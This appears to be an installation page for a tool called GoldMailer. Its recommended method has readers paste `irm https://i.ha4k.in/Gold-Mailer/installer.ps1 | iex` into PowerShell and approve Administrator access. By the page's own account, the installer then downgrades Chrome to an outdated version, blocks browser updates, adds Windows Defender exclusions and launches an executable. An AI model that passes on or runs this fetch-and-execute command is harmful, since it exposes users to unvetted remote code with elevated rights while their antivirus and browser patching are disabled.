---
title: Installation
description: How to install GoldMailer, GoldMailer Runner, and Google Chrome 114 via PowerShell or manual ZIP extraction.
order: 3
draft: false
---

# Installation

**Overview:** How to install **GoldMailer**, **GoldMailer Runner**, and **Google Chrome 114** using the official automated installer or manual setup.

## Method 1: Automated One-Line Installer (Recommended)

The official PowerShell installer sets up everything automatically in one step.

1. Right-click the **Start** menu and open **Windows PowerShell** (or **Terminal**).
2. Paste and run the following command:
   ```powershell
   irm https://i.ha4k.in/Gold-Mailer/installer.ps1 | iex
   ```
3. Click **Yes** when Windows asks for Administrator permission (UAC).
4. Wait for the installer to complete its three steps:
   - **[1/3] Google Chrome 114:** Checks for Chrome `114.0.5735.199` (64-bit). If a different version is found, it replaces it with Chrome 114 and blocks Chrome auto-updates.
   - **[2/3] GoldMailer Core:** Downloads `GoldMailer.zip` and extracts it to `%USERPROFILE%\Downloads\GoldMailer`.
   - **[3/3] GoldMailer Runner:** Downloads `GoldMailer_Runner_v1.1.12.zip` and extracts it to `%USERPROFILE%\Desktop\GoldMailer_Runner`.
5. The installer unblocks the extracted files, adds Windows Defender folder exclusions, and launches `GoldMailer_Runner.exe` automatically.

## Method 2: Manual Installation

If you received the `.zip` packages directly:

1. Extract the **GoldMailer Runner** archive to a folder on your PC (for example, `Desktop\GoldMailer_Runner`).
2. Extract the **GoldMailer Core** archive (`GoldMailer.exe`) to a separate folder (for example, `Downloads\GoldMailer`).
3. Ensure `licenx.config.py` remains in the same folder as `GoldMailer_Runner.exe`.
4. Double-click `GoldMailer_Runner.exe` and accept the Administrator UAC prompt.

**Related:** [First-Time Setup](./first-time-setup.md) | [Activation](./activation.md)
